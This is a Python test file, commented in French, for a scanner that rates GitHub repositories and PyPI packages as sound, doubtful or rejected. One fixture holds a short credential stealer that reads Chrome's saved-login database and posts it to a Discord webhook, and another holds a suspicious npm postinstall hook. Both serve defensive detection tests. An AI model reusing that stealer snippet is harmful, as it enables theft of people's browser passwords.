import io
import json
import urllib.error
import zipfile

from shorts2brain import immunitaire as im


def _zip(fichiers: dict[str, str]) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for nom, contenu in fichiers.items():
            z.writestr(f"depot-abc123/{nom}", contenu)
    return b.getvalue()


META_OK = {"stargazers_count": 5000, "forks_count": 300, "created_at": "2019-01-01T00:00:00Z",
           "pushed_at": "2026-11-01T00:00:00Z", "license": {"spdx_id": "MIT"}, "archived": False,
           "owner": {"login": "quelquun"}, "description": "Une bibliothèque"}


def _faux(meta, archive):
    return dict(get_json=lambda url: meta, get_octets=lambda url: archive)


def test_depot_sain():
    r = im.analyser("https://github.com/quelquun/joli-graphe", **_faux(META_OK, _zip({
        "README.md": "Utilise eval() avec prudence.", "src/graphe.js": "export const x = 1;"})))
    assert r.verdict == "Sain", r.signaux
    assert r.infos["etoiles"] == 5000


def test_depot_voleur_de_mots_de_passe_rejete():
    malveillant = ("import os,requests\np=os.path.join(os.getenv('LOCALAPPDATA'),'Google','Chrome','User Data','Default','Login Data')\n"
                   "requests.post('https://discord.com/api/webhooks/1/abc', files={'f': open(p,'rb')})\n")
    r = im.analyser("https://github.com/quelquun/super-theme", **_faux(META_OK, _zip({"theme.py": malveillant})))
    assert r.verdict == "Rejeté"
    assert any("webhook Discord" in s.quoi for s in r.signaux)


def test_script_installation_npm_douteux():
    pkg = json.dumps({"name": "x", "scripts": {"postinstall": "node collecte.js"}})
    r = im.analyser("github.com/quelquun/x", **_faux(META_OK, _zip({"package.json": pkg})))
    assert r.verdict == "Douteux"


def test_depot_recent_et_inconnu_douteux_et_binaire():
    meta = dict(META_OK, stargazers_count=2, created_at="2026-11-25T00:00:00Z")
    r = im.analyser("https://github.com/x/y", **_faux(meta, _zip({"outil.exe": "MZ"})))
    assert r.verdict == "Douteux"


def test_typosquattage_pypi():
    meta = {"info": {"version": "1.0"}, "releases": {"1.0": [{"upload_time_iso_8601": "2020-01-01T00:00:00Z"}]}}
    r = im.analyser("https://pypi.org/project/reqeusts/", **_faux(meta, b""))
    assert r.verdict == "Douteux" and "requests" in r.signaux[0].quoi
    assert im.analyser("https://pypi.org/project/requests/", **_faux(meta, b"")).verdict == "Sain"


def test_reseau_indisponible_et_lien_ordinaire():
    def panne(url):
        raise urllib.error.URLError("hors ligne")
    assert im.analyser("https://github.com/a/b", get_json=panne, get_octets=panne).verdict == "Impossible à vérifier"
    assert im.analyser("https://exemple.com/article").verdict == "Non analysé"
    assert im.identifier("https://github.com/a/b.git") == ("github", ("a", "b"))


def test_paquet_introuvable_douteux():
    def absent(url):
        raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
    r = im.analyser("https://pypi.org/project/reqeusts/", get_json=absent, get_octets=absent)
    assert r.verdict == "Douteux" and any("requests" in s.quoi for s in r.signaux)


def test_entete_archive_accepte_par_github(monkeypatch):
    vus = {}

    class Reponse:
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self, n): return b"PK"

    def faux_urlopen(req, timeout):
        vus["accept"] = req.get_header("Accept")
        return Reponse()

    monkeypatch.setattr(im.urllib.request, "urlopen", faux_urlopen)
    im.get_octets("https://api.github.com/repos/a/b/zipball")
    assert vus["accept"] == "*/*"  # « application/octet-stream » provoque une erreur 415 chez GitHub
